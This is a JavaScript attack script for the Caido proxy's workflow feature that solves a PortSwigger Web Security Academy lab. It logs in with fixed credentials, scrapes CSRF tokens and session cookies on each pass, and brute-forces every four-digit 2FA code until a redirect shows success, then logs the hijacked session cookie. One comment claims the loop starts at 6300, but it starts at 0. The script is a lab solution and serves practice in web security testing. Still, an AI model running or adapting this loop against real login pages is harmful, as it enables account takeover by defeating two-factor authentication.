/**
 * Lab: PortSwigger Web Security Academy - 2FA bypass using a brute-force attack
 * Tool: Caido (Active Workflow)
 * 
 * Setup & Usage:
 * 1. Create a new Active Workflow: [Active Start] -> [JavaScript] -> [Active End].
 * 2. Paste this code into the [JavaScript] node and save.
 * 3. Right-click any captured request to the lab host -> Run workflow -> select this workflow.
 * 4. Check the Workflow Logs or filter Search/History using HTTPQL:
 *    req.path.eq:"/login2" and resp.code.eq:302
 */



export async function run({ request }, sdk) {
  const host = request.getHost();

  function extractSession(res) {
    const raw = res.getHeader("Set-Cookie") || res.getHeader("set-cookie");
    if (!raw) return null;
    const list = Array.isArray(raw) ? raw : [raw];
    for (const c of list) {
      const match = String(c).match(/session=([^;]+)/);
      if (match) return match[1];
    }
    return null;
  }

  function extractCsrf(res) {
    const body = res.getBody()?.toText() || "";
    const match = body.match(/name="csrf"\s+value="([^"]+)"/);
    return match ? match[1] : null;
  }

  // Iterate codes from 6300 to 9999 with timeout protection
  for (let i = 0; i <= 9999; i++) {
    try {
      const code = i.toString().padStart(4, "0");

      // 1. GET /login
      const spec1 = new RequestSpec(`https://${host}/login`);
      spec1.setMethod("GET");
      const { response: res1 } = await sdk.requests.send(spec1);
      let session = extractSession(res1);
      const csrf1 = extractCsrf(res1);
      if (!csrf1) { i--; continue; }

      // 2. POST /login
      const spec2 = new RequestSpec(`https://${host}/login`);
      spec2.setMethod("POST");
      spec2.setHeader("Content-Type", "application/x-www-form-urlencoded");
      if (session) spec2.setHeader("Cookie", `session=${session}`);
      spec2.setBody(`csrf=${csrf1}&username=carlos&password=montoya`);
      const { response: res2 } = await sdk.requests.send(spec2);
      session = extractSession(res2) || session;

      // 3. GET /login2
      const spec3 = new RequestSpec(`https://${host}/login2`);
      spec3.setMethod("GET");
      if (session) spec3.setHeader("Cookie", `session=${session}`);
      const { response: res3 } = await sdk.requests.send(spec3);
      session = extractSession(res3) || session;
      const csrf2 = extractCsrf(res3);
      if (!csrf2) { i--; continue; }

      // 4. POST /login2
      const spec4 = new RequestSpec(`https://${host}/login2`);
      spec4.setMethod("POST");
      spec4.setHeader("Content-Type", "application/x-www-form-urlencoded");
      if (session) spec4.setHeader("Cookie", `session=${session}`);
      spec4.setBody(`csrf=${csrf2}&mfa-code=${code}`);
      const { response: res4 } = await sdk.requests.send(spec4);

      if (res4.getCode() === 302) {
        const finalSession = extractSession(res4) || session;
        sdk.console.log(`[SUCCESS] Code found: ${code} | New session cookie: session=${finalSession}`);
        break;
      }

      if (i % 100 === 0) {
        sdk.console.log(`Checked up to code: ${code}...`);
      }
    } catch (err) {
      sdk.console.log(`[WARN] Network lag on ${i}, retrying...`);
      i--;
    }
  }
}
